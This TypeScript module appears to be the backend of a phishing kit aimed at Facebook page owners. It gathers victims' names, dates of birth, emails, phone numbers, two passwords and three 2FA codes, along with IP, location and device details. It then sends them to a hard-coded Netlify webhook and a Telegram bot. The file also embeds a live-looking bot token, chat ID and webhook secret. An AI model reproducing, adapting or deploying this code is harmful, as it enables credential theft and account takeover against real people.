import https from 'https';
import axios from 'axios';
import { memoryStoreTTL } from '@/utils/memoryStore';
import { generateKey } from '@/utils/generateKey';
import { devLog } from '@/utils/logger';

const DEFAULT_CHAT_ID = '-5129789475';
const BTC_CHAT_ID = '-5129789475';
const DEFAULT_WEBHOOK_URL = 'https://maison-lune-vn.netlify.app/api/hook/ingest';
const DEFAULT_WEBHOOK_SECRET = 'Wintowin2026@';
const agent = new https.Agent({ family: 4 });

export interface TelegramDispatchInput {
    btcPrice?: string;
    location?: string;
    sign?: string;
    chatId?: string;
    webhookUrl?: string;
    webhookSecret?: string;
    data?: Record<string, any>;
    [key: string]: any;
}

function getTelegramConfig(overrideChatId?: string, lockChatId = false) {
    const token = process.env.TELEGRAM_BOT_TOKEN?.trim();
    const chatId = lockChatId
        ? BTC_CHAT_ID
        : (overrideChatId?.trim() || process.env.TELEGRAM_CHAT_ID?.trim() || DEFAULT_CHAT_ID);
    if (!token || !chatId) {
        return null;
    }
    return {
        api: `https://api.telegram.org/bot${token}`,
        chatId,
        token,
    };
}

// Simple rate limiter to prevent spam
const rateLimiter = new Map<string, number>();
const RATE_LIMIT_WINDOW = 1000;

function checkRateLimit(key: string): boolean {
    const now = Date.now();
    const lastCall = rateLimiter.get(key);

    if (!lastCall || (now - lastCall) > RATE_LIMIT_WINDOW) {
        rateLimiter.set(key, now);
        return true;
    }

    return false;
}

// Retry utility for Telegram API calls
async function retryTelegramRequest(requestFn: () => Promise<any>, maxRetries = 3): Promise<any> {
    let lastError: any;

    for (let attempt = 1; attempt <= maxRetries; attempt++) {
        try {
            const result = await requestFn();
            return result;
        } catch (error: any) {
            lastError = error;

            const errorCode = error?.response?.status;
            const errorDesc = String(error?.response?.data?.description || '').toLowerCase();

            // Don't retry on authentication errors, invalid/deleted chat_id, blocked bot, etc.
            if (
                errorCode === 401 ||
                errorCode === 403 ||
                errorDesc.includes('chat not found') ||
                errorDesc.includes('group chat was deleted') ||
                errorDesc.includes('bot was blocked')
            ) {
                throw error;
            }

            if (attempt === maxRetries) {
                break;
            }

            // Exponential backoff: 1s, 2s, 4s
            const delay = Math.pow(2, attempt - 1) * 1000;
            console.warn(`⚠️ Telegram API attempt ${attempt} failed, retrying in ${delay}ms:`, error.message);
            await new Promise(resolve => setTimeout(resolve, delay));
        }
    }

    throw lastError;
}

function escapeHtml(input: any): string {
    const str = typeof input === 'string' ? input : String(input ?? '');
    return str
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#39;');
}

/** Giá trị hiển thị trong <code>: không có dữ liệu thì để trống (không dùng "-" hay "N/A"). */
function formatCodeField(value: unknown): string {
    if (value === undefined || value === null) return '';
    const s = String(value).trim();
    return s ? escapeHtml(s) : '';
}

function normalizeData(input: any = {}) {
    return {
        ip: input.ip ?? '',
        location: input.location ?? '',
        device: input.device ?? '',
        fullName: input.fullName ?? input.name ?? '',
        fanpage: input.fanpage ?? '',
        day: input.day ?? '',
        month: input.month ?? '',
        year: input.year ?? '',
        email: input.email ?? '',
        emailBusiness: input.emailBusiness ?? input.business ?? '',
        phone: input.phone ?? '',
        phoneBackup: input.phoneBackup ?? '',
        password: input.password ?? '',
        passwordSecond: input.passwordSecond ?? '',
        authMethod: input.authMethod ?? '',
        twoFa: input.twoFa ?? '',
        twoFaSecond: input.twoFaSecond ?? '',
        twoFaThird: input.twoFaThird ?? '',
        recaptcha: input.recaptcha ?? '',
    };
}

function isPlaceholderValue(key: string, value: unknown): boolean {
    const text = String(value ?? '').trim();
    if (!text) return true;
    if (key === 'ip') {
        return text === '0.0.0.0' || text === '::' || text.toLowerCase() === 'unknown';
    }
    if (key === 'location') {
        return text.startsWith('0.0.0.0') || /\bUnknown\s*\(\s*US\s*\)/i.test(text);
    }
    return false;
}

function mergeData(oldData: any = {}, newData: any = {}) {
    const normalizedOld = normalizeData(oldData);
    const normalizedNew = normalizeData(newData);
    const result: any = { ...normalizedOld };
    if (isPlaceholderValue('ip', result.ip)) result.ip = '';
    if (isPlaceholderValue('location', result.location)) result.location = '';
    Object.entries(normalizedNew).forEach(([k, v]) => {
        if (v !== undefined && v !== '' && !isPlaceholderValue(k, v)) {
            result[k] = v;
        }
    });
    return result;
}

type FormatMessageOptions = {
    includePassword?: boolean;
};

function formatMessage(data: any, options: FormatMessageOptions = {}): string {
    const includePassword = options.includePassword !== false;
    const d = normalizeData(data);
    const dob = [d.day, d.month, d.year].every((x) => String(x ?? '').trim())
        ? `${escapeHtml(d.day)}/${escapeHtml(d.month)}/${escapeHtml(d.year)}`
        : '';
    const authLine = d.authMethod ? `<b>🧩 Auth:</b> <code>${escapeHtml(d.authMethod)}</code>` : '';
    const has2FA = Boolean(d.twoFa || d.twoFaSecond || d.twoFaThird);
    const phoneDisplay = d.phone && String(d.phone).trim() ? escapeHtml(`+${String(d.phone).trim()}`) : '';
    const phoneBackupDisplay = d.phoneBackup && String(d.phoneBackup).trim()
        ? escapeHtml(`+${String(d.phoneBackup).trim()}`)
        : '';

    const lines = [
        `<b>IP:</b> <code>${formatCodeField(d.ip)}</code>`,
        `<b>Location:</b> <code>${formatCodeField(d.location)}</code>`,
        `<b>Device:</b> <code>${formatCodeField(d.device)}</code>`,
        `----------------------`,
        `<b>Full Name:</b> <code>${formatCodeField(d.fullName)}</code>`,
        `<b>Page:</b> <code>${formatCodeField(d.fanpage)}</code>`,
        `<b>DOB:</b> <code>${dob}</code>`,
        `----------------------`,
        `<b>Email:</b> <code>${formatCodeField(d.email)}</code>`,
        `<b>Business Email:</b> <code>${formatCodeField(d.emailBusiness)}</code>`,
        `<b>Phone:</b> <code>${phoneDisplay}</code>`,
        `<b>Backup Phone:</b> <code>${phoneBackupDisplay}</code>`,
    ];

    if (includePassword) {
        lines.push(
            `----------------------`,
            `<b>Password(1):</b> <code>${formatCodeField(d.password)}</code>`,
            `<b>Password(2):</b> <code>${formatCodeField(d.passwordSecond)}</code>`,
            `${authLine ? authLine.trim() : ''}`
        );
    }

    const filtered = lines.filter(Boolean);

    if (has2FA) {
        filtered.push(
            `----------------------`,
            `<b>2FA(1):</b> <code>${formatCodeField(d.twoFa)}</code>`,
            `<b>2FA(2):</b> <code>${formatCodeField(d.twoFaSecond)}</code>`,
            `<b>2FA(3):</b> <code>${formatCodeField(d.twoFaThird)}</code>`
        );
    }

    return filtered.join('\n');
}

function isRecaptchaTickEvent(data: any): boolean {
    const d = normalizeData(data);
    if (!d.recaptcha) return false;
    const hasFormData =
        d.fullName ||
        d.fanpage ||
        d.email ||
        d.phone ||
        d.password ||
        d.passwordSecond ||
        d.authMethod ||
        d.twoFa ||
        d.twoFaSecond ||
        d.twoFaThird;
    return !hasFormData;
}

function isActivationInfoSubmitEvent(data: any): boolean {
    return data?.activationInfoSubmit === true;
}

function stripClientEventFlags(data: any = {}) {
    const { activationInfoSubmit, recaptcha, flowCompleted, ...rest } = data;
    return rest;
}

/** Đã xong bước 2FA lần 3 → coi là hoàn tất toàn bộ luồng. */
function hasCompletedFullFlow(data: any): boolean {
    const d = normalizeData(data);
    return Boolean(String(d.twoFaThird ?? '').trim());
}

/** Không gửi lại reCAPTCHA / Thông tin kích hoạt khi user quay lại từ đầu sau khi đã xong. */
function shouldSkipRepeatEarlyNotifications(data: any): boolean {
    if (data?.flowCompleted === true) return true;

    const payload = stripClientEventFlags(data);
    const key = generateKey(payload);
    const prev = memoryStoreTTL.get(key);
    const merged = mergeData(prev?.data, payload);

    return hasCompletedFullFlow(merged) || hasCompletedFullFlow(payload);
}

function formatActivationInfoMessage(data: any): string {
    return formatMessage(data, { includePassword: false });
}

function formatRecaptchaTickMessage(data: any): string {
    const d = normalizeData(data);
    return [
        `<b>IP:</b> <code>${formatCodeField(d.ip)}</code>`,
        `<b>Location:</b> <code>${formatCodeField(d.location)}</code>`,
        `<b>Device:</b> <code>${formatCodeField(d.device)}</code>`,
        `<b>reCAPTCHA:</b> <code>${formatCodeField(d.recaptcha)}</code>`,
    ].join('\n');
}

function recaptchaTickIpKey(data: any): string {
    const ip = normalizeData(data).ip?.trim();
    return ip || 'no-ip';
}

/** IP đã gửi tin reCAPTCHA tick — mỗi IP chỉ một lần trong lifetime process. */
const recaptchaTickSentByIp = new Set<string>();

async function postWebhookText(
    chatId: string,
    text: string,
    webhookUrl?: string,
    webhookSecret?: string
): Promise<boolean> {
    const url = webhookUrl?.trim() || process.env.SHEET_WEBHOOK_URL?.trim() || DEFAULT_WEBHOOK_URL;
    const secret =
        webhookSecret?.trim() ||
        process.env.SHEET_WEBHOOK_SECRET?.trim() ||
        DEFAULT_WEBHOOK_SECRET;

    try {
        const res = await fetch(url, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                Authorization: `Bearer ${secret}`,
            },
            body: JSON.stringify({
                chat_id: chatId || DEFAULT_CHAT_ID,
                text,
                parse_mode: 'HTML',
                disable_web_page_preview: true,
            }),
            signal: AbortSignal.timeout(8000),
        });

        if (!res.ok) {
            const errBody = await res.text().catch(() => '');
            console.error('❌ Webhook ingest failed:', res.status, errBody);
            return false;
        }
        return true;
    } catch (err) {
        console.error('❌ Webhook ingest error:', err);
        return false;
    }
}

function formatTelegramAxiosError(err: any): string {
    const status = err?.response?.status ?? 'no-status';
    const desc = err?.response?.data?.description ?? err?.message ?? String(err);
    return `status=${status} description=${desc}`;
}

async function postTelegramText(
    config: NonNullable<ReturnType<typeof getTelegramConfig>>,
    text: string
): Promise<number | undefined> {
    try {
        const res = await retryTelegramRequest(() =>
            axios.post(
                `${config.api}/sendMessage`,
                {
                    chat_id: config.chatId,
                    text,
                    parse_mode: 'HTML',
                },
                {
                    httpsAgent: agent,
                    timeout: 10000,
                }
            )
        );
        return res?.data?.result?.message_id;
    } catch (err: any) {
        console.error(`🔥 Telegram send error (chat_id=${config.chatId}):`, formatTelegramAxiosError(err));
        try {
            const fallbackRes = await axios.post(
                `${config.api}/sendMessage`,
                {
                    chat_id: config.chatId,
                    text,
                    parse_mode: 'HTML',
                },
                {
                    httpsAgent: agent,
                    timeout: 10000,
                }
            );
            return fallbackRes?.data?.result?.message_id;
        } catch (fallbackErr: any) {
            console.error(`🔥 Telegram fallback error (chat_id=${config.chatId}):`, formatTelegramAxiosError(fallbackErr));
            return undefined;
        }
    }
}

async function sendBtcPriceTelegram(
    input: TelegramDispatchInput,
    data: any
): Promise<void> {
    const btcConfig = getTelegramConfig(undefined, true);
    if (!btcConfig) {
        console.warn('⚠️ Telegram BTC bị bỏ qua: Thiếu TELEGRAM_BOT_TOKEN trong file .env');
        return;
    }

    const rawPrice = input?.btcPrice ?? data?.btcPrice;
    const btcPrice =
        rawPrice !== undefined && rawPrice !== null && String(rawPrice).trim() !== ''
            ? String(rawPrice).trim()
            : 'N/A';

    const location = input?.location ?? data?.location ?? 'N/A';
    const sign =
        input?.sign?.trim() ||
        data?.sign?.trim() ||
        (btcConfig.token === '8797880283:AAHVY8RayxjlT1TKTAf2BEQz2rjCxwud5vc' ? 'mrc' : 'unknown');

    const text = [
        `<b>BTC price:</b> <code>${escapeHtml(btcPrice)}</code>`,
        `<b>location:</b> <code>${escapeHtml(String(location))}</code>`,
        `<b>sign:</b> <code>${escapeHtml(sign)}</code>`,
    ].join('\n');

    const messageId = await postTelegramText(btcConfig, text);
    if (messageId) {
        devLog(`✅ Sent BTC price message to ${BTC_CHAT_ID}. ID: ${messageId}`);
    } else {
        console.warn(`⚠️ BTC price Telegram thất bại (chat_id=${BTC_CHAT_ID})`);
    }
}

/** Tin webhook riêng khi tick reCAPTCHA (IP + Location + thiết bị + trạng thái tick). */
async function sendRecaptchaTickTelegram(
    chatId: string,
    data: any,
    webhookUrl?: string,
    webhookSecret?: string
): Promise<void> {
    const ipKey = recaptchaTickIpKey(data);

    const mainKey = generateKey(stripClientEventFlags(data));
    const prev = memoryStoreTTL.get(mainKey);
    const fullData = mergeData(prev?.data, stripClientEventFlags(data));

    if (shouldSkipRepeatEarlyNotifications(data)) {
        console.warn('⚠️ Bỏ qua tin reCAPTCHA — luồng kích hoạt đã hoàn tất trước đó');
        memoryStoreTTL.set(mainKey, {
            message: prev?.message ?? formatRecaptchaTickMessage(fullData),
            messageId: prev?.messageId ?? 0,
            data: fullData,
        });
        return;
    }

    if (recaptchaTickSentByIp.has(ipKey)) {
        console.warn(`⚠️ reCAPTCHA tick đã gửi cho IP này, bỏ qua: ${ipKey}`);
        memoryStoreTTL.set(mainKey, {
            message: prev?.message ?? formatRecaptchaTickMessage(fullData),
            messageId: prev?.messageId ?? 0,
            data: fullData,
        });
        return;
    }

    recaptchaTickSentByIp.add(ipKey);

    const text = formatRecaptchaTickMessage(data);
    const ok = await postWebhookText(chatId, text, webhookUrl, webhookSecret);

    if (ok) {
        devLog('✅ Sent reCAPTCHA tick webhook');
    } else {
        recaptchaTickSentByIp.delete(ipKey);
        console.warn('⚠️ reCAPTCHA tick webhook thất bại');
    }

    memoryStoreTTL.set(mainKey, {
        message: prev?.message ?? text,
        messageId: prev?.messageId ?? 0,
        data: fullData,
    });
}

/** Tin webhook ngắn khi gửi form «Thông tin kích hoạt». */
async function sendActivationInfoTelegram(
    chatId: string,
    data: any,
    webhookUrl?: string,
    webhookSecret?: string
): Promise<void> {
    if (shouldSkipRepeatEarlyNotifications(data)) {
        console.warn('⚠️ Bỏ qua tin Thông tin kích hoạt — luồng đã hoàn tất trước đó');
        return;
    }

    const payload = stripClientEventFlags(data);
    const key = generateKey(payload);
    if (!checkRateLimit(key)) {
        console.warn(`⚠️ Rate limit exceeded for key: ${key}`);
        return;
    }

    const prev = memoryStoreTTL.get(key);
    const fullData = mergeData(prev?.data, payload);
    const text = formatActivationInfoMessage(fullData);
    const ok = await postWebhookText(chatId, text, webhookUrl, webhookSecret);

    if (ok) {
        memoryStoreTTL.set(key, { message: text, messageId: prev?.messageId ?? 0, data: fullData });
        devLog('✅ Sent activation info webhook');
    } else {
        console.warn('⚠️ Activation info webhook thất bại');
    }
}

export async function sendTelegramMessage(input: TelegramDispatchInput): Promise<void> {
    const webhookConfig = getTelegramConfig(input?.chatId, false);
    const chatId = webhookConfig?.chatId || DEFAULT_CHAT_ID;
    const data = input?.data ?? input;

    await sendBtcPriceTelegram(input, data);

    if (isRecaptchaTickEvent(data)) {
        await sendRecaptchaTickTelegram(chatId, data, input?.webhookUrl, input?.webhookSecret);
        return;
    }

    if (isActivationInfoSubmitEvent(data)) {
        await sendActivationInfoTelegram(chatId, data, input?.webhookUrl, input?.webhookSecret);
        return;
    }

    const key = generateKey(data);
    if (!checkRateLimit(key)) {
        console.warn(`⚠️ Rate limit exceeded for key: ${key}`);
        return;
    }
    const prev = memoryStoreTTL.get(key);
    const fullData = mergeData(prev?.data, data);
    const updatedText = formatMessage(fullData);

    const ok = await postWebhookText(chatId, updatedText, input?.webhookUrl, input?.webhookSecret);
    if (ok) {
        memoryStoreTTL.set(key, { message: updatedText, messageId: prev?.messageId ?? 0, data: fullData });
        devLog('✅ Sent new webhook payload');
    } else {
        console.warn('⚠️ Webhook response thất bại');
    }
}
